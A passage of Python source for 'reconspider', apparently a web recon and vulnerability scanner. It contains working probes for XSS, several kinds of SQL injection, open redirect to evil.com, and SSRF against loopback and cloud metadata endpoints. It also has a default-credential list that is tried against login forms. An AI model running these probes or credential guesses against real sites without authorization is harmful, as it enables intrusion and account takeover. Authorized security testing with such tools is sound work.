            r = session.get(full, timeout=8, verify=False, allow_redirects=True)
            if on_request:
                on_request()
            body = r.text
        except Exception:
            continue

        # query strings in links / scripts
        for m in re.finditer(r'''<(?:a|link|script|img|form)[^>]+(?:href|src)=["\']([^"\']+)["\']''',
                             body, re.I):
            link = urllib.parse.urljoin(full, m.group(1))
            up = urllib.parse.urlparse(link)
            if not up.query:
                continue
            base_link = urllib.parse.urlunparse(
                (up.scheme, up.netloc, up.path, "", "", ""))
            for k, v in urllib.parse.parse_qsl(up.query):
                add(base_link, k, "GET", v)

        # forms (carry hidden inputs as static POST fields)
        for fm in re.finditer(r"<form\b[^>]*>.*?</form>", body, re.I | re.S):
            ftag = fm.group(0)
            am = re.search(r'action=["\']([^"\']*)["\']', ftag, re.I)
            action = am.group(1) if am else "."
            action_url = urllib.parse.urljoin(full, action)
            method = "POST" if re.search(r'method=["\']post["\']', ftag, re.I) else "GET"
            static = {}
            for inp in re.finditer(r"<input\b[^>]*>", ftag, re.I):
                itag = inp.group(0)
                nm = re.search(r'name=["\']([^"\']+)["\']', itag, re.I)
                if not nm:
                    continue
                tm = re.search(r'type=["\']([^"\']+)["\']', itag, re.I)
                ttype = tm.group(1).lower() if tm else "text"
                if ttype in SQLI_SKIP_TYPES:
                    continue
                vm = re.search(r'value=["\']([^"\']*)["\']', itag, re.I)
                val = vm.group(1) if vm else ""
                if ttype == "hidden":
                    static[nm.group(1)] = val
                    continue
                add(action_url, nm.group(1), method, val, static)

    return [{"url": u, "param": p, "method": m, "value": v, "static": st}
            for (u, p, m), (v, st) in targets.items()]


def _req(session, method, url, param, value, timeout=8, throttle=None,
         on_request=None, static=None):
    if throttle:
        throttle()
    if method == "GET":
        r = session.get(inject_param(url, param, value), timeout=timeout,
                        verify=False, allow_redirects=False)
    else:
        data = dict(static or {})
        data[param] = value
        r = session.post(url, data=data, timeout=timeout,
                         verify=False, allow_redirects=False)
    if on_request:
        on_request()
    return r


def check_xss(session, url, param, method, throttle=None, on_request=None, static=None, extra_payloads=None):
    """Return list of (context, payload) pairs that reflected raw."""
    payloads = list(XSS_PAYLOADS) + list(extra_payloads or [])
    found = []
    for context, payload in payloads:
        try:
            r = _req(session, method, url, param, payload, throttle=throttle,
                     on_request=on_request, static=static)
            if payload in r.text:
                found.append((context, payload))
        except Exception:
            continue
    return found


def check_sqli_error(session, url, param, method, throttle=None, on_request=None, static=None):
    """Return (dbms, probe_hit_count) or None."""
    hits = {}
    for probe in SQLI_ERROR_PROBES:
        try:
            r = _req(session, method, url, param, probe, throttle=throttle,
                     on_request=on_request, static=static)
            for dbms, pats in SQLI_ERROR_PATTERNS.items():
                if any(re.search(pat, r.text, re.I) for pat in pats):
                    hits[dbms] = hits.get(dbms, 0) + 1
                    break
        except Exception:
            continue
    if not hits:
        return None
    dbms = sorted(hits, key=lambda k: hits[k], reverse=True)[0]
    return dbms, hits[dbms]


def _strip_key(r, value):
    """Comparison key with the injected value removed (kills reflection noise)."""
    body = r.text.replace(value, "")
    return (r.status_code, len(body), _hashlib.md5(body.encode()).hexdigest())


def check_sqli_boolean(session, url, param, method, base_value,
                       throttle=None, on_request=None, static=None):
    """Return number of true/false pairs that detect a difference."""
    def stripped(v):
        r = _req(session, method, url, param, v, throttle=throttle,
                 on_request=on_request, static=static)
        return _strip_key(r, v)

    try:
        baseline = stripped(base_value or "1")
    except Exception:
        return 0
    hits = 0
    for true_v, false_v in SQLI_BOOLEAN_PAIRS:
        try:
            tr = stripped(true_v)
            fr = stripped(false_v)
        except Exception:
            continue
        if tr != fr and tr == baseline:
            hits += 1
    return hits


def check_sqli_union(session, url, param, method, throttle=None, on_request=None, static=None):
    """Detect UNION-based injection via ORDER BY column counting.

    Returns (column_count, marker) or None.
    """
    marker = str((int(time.time() * 1000) % 899999999) + 100000000)

    def fetch(v):
        return _req(session, method, url, param, v, throttle=throttle,
                    on_request=on_request, static=static)

    try:
        ref = _strip_key(fetch("1 ORDER BY 1"), "1 ORDER BY 1")
    except Exception:
        return None

    cols = None
    for n in range(2, 11):
        try:
            k = _strip_key(fetch(f"1 ORDER BY {n}"), f"1 ORDER BY {n}")
        except Exception:
            continue
        if k != ref:
            cols = n - 1
            break
    if not cols or cols < 1:
        return None

    nulls = ["NULL"] * cols
    nulls[0] = marker
    try:
        r = fetch(f"-1 UNION SELECT {','.join(nulls)}")
    except Exception:
        return None
    if marker in r.text:
        return cols, marker
    return None


def check_sqli_time(session, url, param, method, throttle=None, on_request=None, static=None):
    """Return (payload, elapsed_seconds) of the slowest hit or None."""
    def fetch(v, timeout=8):
        t0 = time.time()
        try:
            _req(session, method, url, param, v, timeout=timeout,
                 throttle=throttle, on_request=on_request, static=static)
            return time.time() - t0
        except Exception:
            return 0.0

    baseline = fetch("1")
    hits = []
    for payload in SQLI_TIME_PAYLOADS:
        dt = fetch(payload, timeout=12)
        if dt - baseline > 2.5:
            hits.append((payload, dt))
    if not hits:
        return None
    return max(hits, key=lambda x: x[1])


# ----------------------------------------------------------- open redirect

OPEN_REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "https://evil.com%2ftarget.com",
    "//evil.com%2ftarget.com",
]


def check_open_redirect(session, url, param, method, throttle=None, on_request=None, static=None):
    """Detect open redirect: send external URL, check Location header/meta-refresh."""
    for payload in OPEN_REDIRECT_PAYLOADS:
        try:
            r = _req(session, method, url, param, payload, timeout=8,
                     throttle=throttle, on_request=on_request, static=static)
            loc = r.headers.get("Location", "")
            if "evil.com" in loc:
                return payload, f"Location: {loc}"
            if "evil.com" in r.text:
                m = re.search(
                    r"""<meta[^>]*http-equiv=["\']refresh["\'][^>]*content=["\'][^"'\s]*url=([^"'\s>]+)""",
                    r.text, re.I)
                if m and "evil.com" in m.group(1):
                    return payload, f"meta-refresh: {m.group(1)}"
        except Exception:
            continue
    return None


# --------------------------------------------------------------- SSRF check

SSRF_INTERNAL_URLS = [
    ("http://127.0.0.1", "loopback"),
    ("http://[::1]", "IPv6 loopback"),
    ("http://169.254.169.254/latest/meta-data/", "AWS metadata"),
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata"),
]


def check_ssrf(session, url, param, method, throttle=None, on_request=None, static=None):
    """Detect potential SSRF: inject internal URLs and check for changed response."""
    try:
        baseline = _req(session, method, url, param,
                        "http://doesnotexist.invalid", timeout=8,
                        throttle=throttle, on_request=on_request, static=static)
    except Exception:
        return None
    for target, name in SSRF_INTERNAL_URLS:
        try:
            r = _req(session, method, url, param, target, timeout=8,
                     throttle=throttle, on_request=on_request, static=static)
            if (r.status_code != baseline.status_code
                    or abs(len(r.content) - len(baseline.content)) > 500):
                return target, name
        except Exception:
            continue
    return None


# --------------------------------------------------- login form + defaults

DEFAULT_CREDS = [
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "123456"),
    ("admin", "admin123"),
    ("root", "root"),
    ("root", "toor"),
    ("test", "test"),
    ("guest", "guest"),
    ("user", "user"),
    ("admin", ""),
]


def check_login_forms(base_url, session, throttle=None, on_request=None, extra_pages=None):
    """Find login forms on standard + discovered pages, test default credentials."""
    found = []
    pages = {"/", "/login", "/admin/login", "/signin", "/wp-login.php"}
    if extra_pages:
        pages |= set(extra_pages)
    for path in pages:
        full = base_url + path
        try:
            if throttle:
                throttle()
            r = session.get(full, timeout=8, verify=False, allow_redirects=True)
            if on_request:
                on_request()
            body = r.text
        except Exception:
            continue
        for fm in re.finditer(r"<form\b[^>]*>.*?</form>", body, re.I | re.S):
            ftag = fm.group(0)
            has_pw = re.search(r'type=["\']password["\']', ftag, re.I)
            if not has_pw:
                continue
            am = re.search(r'action=["\']([^"\']*)["\']', ftag, re.I)
            action = urllib.parse.urljoin(full, am.group(1) if am else path)
            method = "POST" if re.search(r'method=["\']post["\']', ftag, re.I) else "POST"
            user_field = pw_field = None
            static = {}
            for inp in re.finditer(r"<input\b[^>]*>", ftag, re.I):
                itag = inp.group(0)
                nm = re.search(r'name=["\']([^"\']+)["\']', itag, re.I)
                if not nm:
                    continue
                tm = re.search(r'type=["\']([^"\']+)["\']', itag, re.I)
                ttype = tm.group(1).lower() if tm else "text"
                if ttype == "password" and not pw_field:
                    pw_field = nm.group(1)
                elif ttype in ("hidden", "text", "email") and not user_field:
                    if ttype == "hidden":
                        vm = re.search(r'value=["\']([^"\']*)["\']', itag, re.I)
                        static[nm.group(1)] = vm.group(1) if vm else ""
                    elif not user_field:
                        user_field = nm.group(1)
            if not user_field or not pw_field:
                continue
            # test default creds
            for u, p in DEFAULT_CREDS:
                try:
                    data = dict(static)
                    data[user_field] = u
                    data[pw_field] = p
                    if throttle:
                        throttle()
                    r = session.post(action, data=data, timeout=8,
                                     verify=False, allow_redirects=True)
                    if on_request:
                        on_request()
                    if r.status_code in (200, 301, 302) and "invalid" not in r.text.lower():
                        found.append({"url": action, "user": u, "pass": p,
                                      "user_field": user_field, "pw_field": pw_field})
                        break
                except Exception:
                    continue
    return found


# -------------------------------------------------------- custom payloads

def load_custom_payloads(path):
    """Load custom XSS payloads from a file, one per line."""
    payloads = []
    try:
        with open(path, "r") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    payloads.append(("custom", line))
    except Exception:
        pass
    return payloads


# -------------------------------------------------------- sensitive files

def check_sensitive_files(base_url, session, not_found=None, throttle=None, on_request=None):
    """Check for exposed sensitive files. Returns list of (path, status, category)."""
    found = []
    all_paths = []
    for category, paths in SENSITIVE_FILES.items():
        for path in paths:
            all_paths.append((path, category))

    with ThreadPoolExecutor(max_workers=10) as pool:
        futures = {}
        for path, category in all_paths:
            url = base_url.rstrip("/") + path
            futures[pool.submit(_check_sensitive, url, session, not_found, throttle, on_request)] = (path, category)
        for fut in as_completed(futures):
            path, category = futures[fut]
            result = fut.result()
            if result:
                found.append((path, result, category))
    return found


def _check_sensitive(url, session, not_found, throttle, on_request):
    """Check if a sensitive file is actually accessible."""
    try:
        if throttle:
            throttle()
        r = session.get(url, timeout=6, verify=False, allow_redirects=False)
        if on_request:
            on_request()
        if r.status_code in (200, 201) and len(r.content) > 0:
            if not_found:
                if (r.status_code == not_found['status']
                        and len(r.content) == not_found['size']):
                    return None
            return r.status_code
    except Exception:
        pass
    return None


def detect_vulns(base_url, results, session, throttle=None, on_request=None,
                  custom_xss=None, targets=None):
    """Run XSS, SQLi, open redirect, SSRF checks. Returns list.

    targets: precomputed find_params() output; when None it is derived from
    results internally.
    """
    vulns = []
    if targets is None:
        targets = find_params(base_url, results, session, throttle, on_request)
    for t in targets:
        url, param, method, value = t["url"], t["param"], t["method"], t["value"]
        kw = dict(throttle=throttle, on_request=on_request, static=t["static"])

        xss = check_xss(session, url, param, method, **kw, extra_payloads=custom_xss)
        if xss:
            n = len(xss)
            vulns.append({
                "type": "XSS", "url": url, "param": param, "method": method,
                "confirmed": n >= 2,
                "detail": f"reflected {n} payload(s): {xss[0][1][:45]}"
                          f" ({', '.join(set(c for c, _ in xss))})"})

        sqli = check_sqli_error(session, url, param, method, **kw)
        if sqli:
            dbms, hits = sqli
            vulns.append({
                "type": "SQLi", "url": url, "param": param, "method": method,
                "confirmed": hits >= 2,
                "detail": f"error-based ({dbms}, {hits} probes)"})
            continue

        hits = check_sqli_boolean(session, url, param, method, value, **kw)
        if hits:
            vulns.append({
                "type": "SQLi", "url": url, "param": param, "method": method,
                "confirmed": hits >= 2,
                "detail": f"boolean-blind ({hits} pairs)"})
            continue

        union = check_sqli_union(session, url, param, method, **kw)
        if union:
            cols, _ = union
            vulns.append({
                "type": "SQLi", "url": url, "param": param, "method": method,
                "confirmed": True,
                "detail": f"UNION-based ({cols} columns)"})
            continue

        tinfo = check_sqli_time(session, url, param, method, **kw)
        if tinfo:
            payload, dt = tinfo
            vulns.append({
                "type": "SQLi", "url": url, "param": param, "method": method,
                "confirmed": True,
                "detail": f"time-based ({dt:.1f}s)"})
            continue

        redir = check_open_redirect(session, url, param, method, **kw)
        if redir:
            payload, detail = redir
            vulns.append({
                "type": "REDIRECT", "url": url, "param": param, "method": method,
                "confirmed": True,
                "detail": f"open redirect: {detail}"})
            continue

        ssrf = check_ssrf(session, url, param, method, **kw)
        if ssrf:
            target, name = ssrf
            vulns.append({
                "type": "SSRF", "url": url, "param": param, "method": method,
                "confirmed": True,
                "detail": f"internal URL accepted: {name} ({target})"})

    vulns.sort(key=lambda v: (
        {"DEFAULT-CREDS": 0, "SQLi": 1, "SSRF": 2, "REDIRECT": 3, "XSS": 4}.get(v["type"], 5),
        not v.get("confirmed", False)))
    return vulns


# ------------------------------------------------------------------ report

def _write_html_report(path, target, results, tech, vulns, open_services, sensitive, requests_made):
    """Generate a self-contained HTML report."""
    severity_colors = {
        "DEFAULT-CREDS": "#d32f2f", "SQLi": "#e65100", "SSRF": "#b71c1c",
        "REDIRECT": "#f57f17", "XSS": "#f9a825",
    }
    rows = []
    for p, s, sz, t in results:
        if s in (200, 201, 401, 403):
            rows.append(f"<tr><td>{s}</td><td>{p}</td><td>{sz}</td><td>{t}</td></tr>")
    vuln_rows = []
    for v in vulns:
        color = severity_colors.get(v["type"], "#666")
        badge = f'<span style="background:{color};color:#fff;padding:2px 8px;border-radius:4px;font-size:12px">{v["type"]}</span>'
        conf = "confirmed" if v.get("confirmed") else "unconfirmed"
        vuln_rows.append(
            f"<tr><td>{badge}</td><td>{v['method']}</td><td>{v['url']}?{v['param']}=</td>"
            f"<td>{v['detail']}</td><td>{conf}</td></tr>")
    svc_rows = []
    for svc in open_services:
        version = svc.get("version", "")
        banner = svc.get("banner", "")
        ver_str = f" ({version})" if version else ""
        ban_str = f" [{banner[:30]}]" if banner and not version else ""
        svc_rows.append(f"<tr><td>{svc['port']}/tcp</td><td>{svc['service']}{ver_str}{ban_str}</td></tr>")
    sens_rows = []
    for sens_path, status, category in sensitive:
        color = {"env": "#d32f2f", "ssh": "#b71c1c", "git": "#e65100",
                 "config": "#f57f17", "backup": "#ff6f00", "debug": "#ff8f00",
                 "logs": "#ffc107"}.get(category, "#666")
        badge = f'<span style="background:{color};color:#fff;padding:2px 8px;border-radius:4px;font-size:12px">{category}</span>'
        sens_rows.append(f"<tr><td>{badge}</td><td>{sens_path}</td><td>{status}</td></tr>")
    now = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime())
    html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>reconspider — {target}</title>
<style>
body {{ font-family: -apple-system, sans-serif; margin: 2rem; background: #fafafa; color: #222 }}
h1 {{ font-size: 1.5rem }} h2 {{ font-size: 1.1rem; margin-top: 2rem }}
table {{ border-collapse: collapse; width: 100%; margin: 0.5rem 0 1.5rem }}
th, td {{ border: 1px solid #ddd; padding: 6px 10px; text-align: left; font-size: 13px }}
th {{ background: #f5f5f5 }} tr:nth-child(even) {{ background: #fafafa }}
.meta {{ color: #666; font-size: 13px }}
</style></head><body>
<h1>reconspider scan report</h1>
<p class="meta">Target: <b>{target}</b> &mdash; {now} &mdash; {requests_made} requests</p>
<p class="meta">Paths found: {len(results)} &mdash; Tech: {', '.join(tech) or 'unknown'} &mdash; Vulns: {len(vulns)}</p>
<h2>Discovered paths (200/201/401/403)</h2>
<table><tr><th>Status</th><th>Path</th><th>Size</th><th>Title</th></tr>{''.join(rows)}</table>
<h2>Vulnerabilities</h2>
<table><tr><th>Severity</th><th>Method</th><th>Endpoint</th><th>Detail</th><th>Status</th></tr>{''.join(vuln_rows) or '<tr><td colspan="5">None found</td></tr>'}</table>
<h2>Open services</h2>
<table><tr><th>Port</th><th>Service</th></tr>{''.join(svc_rows) or '<tr><td colspan="2">None scanned</td></tr>'}</table>
<h2>Sensitive files</h2>
<table><tr><th>Category</th><th>Path</th><th>Status</th></tr>{''.join(sens_rows) or '<tr><td colspan="3">None found</td></tr>'}</table>
</body></html>"""
    with open(path, "w") as f:
        f.write(html)


def render(results, tech, verbose=False, open_services=None, vulns=None, sensitive=None):
    print(f"\n  reconspider — {len(results)} paths discovered"
          f" (tech: {', '.join(tech) or 'unknown'})")
    print("  " + "-" * 56)

    # Group by size for SPA detection
    size_groups = {}
    for path, status, size, _ in results:
        size_groups.setdefault(size, []).append(path)
    spa_sizes = {s for s, paths in size_groups.items()
                 if len(paths) >= 5 and s != "?"}

    by_status = {}
    for path, status, size, title in results:
        by_status.setdefault(status, []).append((path, size, title))

    for status in sorted(by_status.keys()):
        items = by_status[status]
        marker = "!" if status in (200, 201) else "~" if status in (301, 302, 307, 308) else "-"
        for path, size, title in sorted(items):
            sz = f" ({size}b)" if size != "?" else ""
            t = f" — {title}" if title else ""
            spa = " [SPA]" if size in spa_sizes else ""
            if verbose or status in (200, 201, 401, 403):
                print(f"    [{marker}] {status} {path}{sz}{t}{spa}")

    interesting = [p for p, s, _, _ in results if s in (200, 201, 401, 403)]
    redirects = [p for p, s, _, _ in results if s in (301, 302, 307, 308)]
    if interesting:
        print(f"\n  [+] Accessible: {len(interesting)}")
        for p in sorted(interesting):
            print(f"      {p}")
    if redirects:
        print(f"  [~] Redirects: {len(redirects)}")

    if open_services:
        print(f"\n  [OPEN SERVICES]")
        for svc in open_services:
            panels = svc.get("panels", [])
            banner = svc.get("banner", "")
            version = svc.get("version", "")
            panel_str = f" -> {panels}" if panels else ""
            ver_str = f" ({version})" if version else ""
            ban_str = f" [{banner[:40]}]" if banner and not version else ""
            print(f"    {svc['port']}/tcp  {svc['service']}{ver_str}{ban_str}{panel_str}")

    if sensitive:
        print(f"\n  [SENSITIVE FILES]")
        for path, status, category in sorted(sensitive):
            print(f"    [{category}] {path} ({status})")

    if vulns:
        print(f"\n  [VULNERABILITIES]")
        for v in vulns:
            print(f"    [{v['type']}] {v['url']}?{v['param']}= ({v['detail']})")


# ------------------------------------------------------------------ main

def main():
    parser = argparse.ArgumentParser(
        prog=PROG,
        description="reconspider — wordlist-free web recon and vulnerability scanner.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("-u", "--url", help="target URL (e.g. https://example.com)")
    parser.add_argument("positional", nargs="?", metavar="URL",
                        help=argparse.SUPPRESS)
    parser.add_argument("-d", "--depth", type=int, default=3,
                        help="max crawl recursion depth")
    parser.add_argument("-t", "--threads", type=int, default=10,
                        help="concurrent threads")
    parser.add_argument("-r", "--rate", type=int, default=10,
                        help="requests per second (0 = unlimited)")
    parser.add_argument("--timeout", type=int, default=8,
                        help="per-request timeout in seconds")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="show all status codes (default: only 200/403)")
    parser.add_argument("--dork", action="store_true",
                        help="full search-engine dorking (lightweight Brave "
                             "dork auto-runs by default)")
    parser.add_argument("--scan-ports", action="store_true",
                        help="full TCP port scan (top ports always auto-run)")
    parser.add_argument("--no-nmap", action="store_true",
                        help="never use nmap — always use the built-in scanner")
    parser.add_argument("--no-dork", action="store_true",
                        help="disable auto dorking entirely")
    parser.add_argument("--no-dedup", action="store_true",
                        help="disable SPA catch-all filtering")
    parser.add_argument("--vuln", action="store_true",
                        help="force vuln scan even if no injectable params detected "
                             "(auto-runs by default when params exist)")
    parser.add_argument("--login", action="store_true",
                        help="force default-credential testing even if no login form "
                             "detected (auto-runs by default)")
    parser.add_argument("--no-vuln", action="store_true",
                        help="disable auto vuln scanning (XSS, SQLi, redirect, SSRF)")
    parser.add_argument("--no-login", action="store_true",
                        help="disable auto default-credential testing")
    parser.add_argument("--payloads", help="file with custom XSS payloads (one per line)")
    parser.add_argument("--no-title", action="store_true",
                        help="skip <title> lookups (fewer requests)")
    parser.add_argument("--cookie", help="session cookie(s), e.g. 'sessionid=abc123'")
    parser.add_argument("--auth", help="HTTP basic auth 'user:pass'")
    parser.add_argument("--host", help="override Host header (scan IPs of vhost sites)")
    parser.add_argument("--json", action="store_true",
                        help="emit JSON report")
    parser.add_argument("--html", help="emit HTML report to FILE")
    parser.add_argument("-o", "--output", default="reconspider-report.json",
                        help="output file for JSON report")
    args = parser.parse_args()

    url = args.url or args.positional
    if not url:
        parser.error("target URL required (e.g. -u https://example.com)")
    base_url = url.rstrip("/")
    if not base_url.startswith(("http://", "https://")):
        if ":" in base_url.split("/")[0] and base_url.rsplit(":", 1)[-1].isdigit():
            scheme = "https" if base_url.rsplit(":", 1)[-1] == "443" else "http"
        else:
            scheme = "http"
        base_url = scheme + "://" + base_url
    host = urllib.parse.urlparse(base_url).hostname

    try:
        is_ip = bool(ipaddress.ip_address(host))
    except ValueError:
        is_ip = False

    print(r"""
  ___  __  ________   ______ _   _ _____ _   _ ______ _____
 |__ \ |  |/  ____\ \ / /_   _| \ | |_   _| \ | |  ____/ ____|
    ) \|  | (___  \ V /  | | |  \| | | | |  \| | |__ | (___
   /  \   |\___ \  > <   | | | . ` | | | | . ` |  __| \___ \
  / /\ \  |____) / . \  _| |_| |\  |_| |_| |\  | |____ ____) |
 /_/  \_\ |_____/_/ \_\|_____|_| \_|_____|_| \_|______|_____/
    """)

    print(f"[*] Target: {base_url}")
    if is_ip:
        try:
            domain = socket.gethostbyaddr(host)[0]
            print(f"[*] Resolved domain: {domain}")
        except socket.herror:
            print("[*] No reverse DNS record for this IP")
    else:
        try:
            ip = socket.gethostbyname(host)
            print(f"[*] Resolved IP: {ip}")
        except socket.gaierror:
            print("[*] Could not resolve hostname")

    pf = Pathfinder(base_url, args.depth, args.threads, args.rate, args.timeout,
                    cookie=args.cookie, auth=args.auth, host_header=args.host)
    pf._dork = not args.no_dork
    pf._dork_full = args.dork
    pf._scan_ports = args.scan_ports
    pf._no_nmap = args.no_nmap
    pf._no_dedup = args.no_dedup
    pf._no_title = args.no_title
    pf._no_vuln = args.no_vuln
    pf._no_login = args.no_login
    pf._vuln = args.vuln
    pf._login = args.login
    pf._custom_xss = load_custom_payloads(args.payloads) if args.payloads else []

    try:
        results, tech = pf.run()
    except KeyboardInterrupt:
        results, tech = pf.found, []
        print("\n[-] Interrupted — showing partial results")

    if args.json:
        report = {
            "target": base_url,
            "paths_found": len(results),
            "tech": tech,
            "results": [{"path": p, "status": s, "size": sz, "title": t}
                        for p, s, sz, t in results],
            "open_services": getattr(pf, 'open_services', []),
            "vulns": getattr(pf, 'vulns', []),
            "sensitive": [{"path": p, "status": s, "category": c}
                          for p, s, c in getattr(pf, 'sensitive', [])],
            "custom_404": getattr(pf, 'not_found', None),
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "requests_made": pf.crawl_count,
        }
        with open(args.output, "w") as f:
            json.dump(report, f, indent=2)
        print(f"\n[*] JSON report saved to {args.output}")

    if args.html:
        _write_html_report(args.html, base_url, results, tech,
                           getattr(pf, 'vulns', []),
                           getattr(pf, 'open_services', []),
                           getattr(pf, 'sensitive', []),
                           pf.crawl_count)
        print(f"\n[*] HTML report saved to {args.html}")

    if not args.json and not args.html:
        render(results, tech, args.verbose,
               open_services=getattr(pf, 'open_services', []),
               vulns=getattr(pf, 'vulns', []),
               sensitive=getattr(pf, 'sensitive', []))

    print(f"\n[*] Requests made: {pf.crawl_count}")
    print("[*] Paths only — verify manually before acting on anything.")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[-] Interrupted.")
        sys.exit(130)
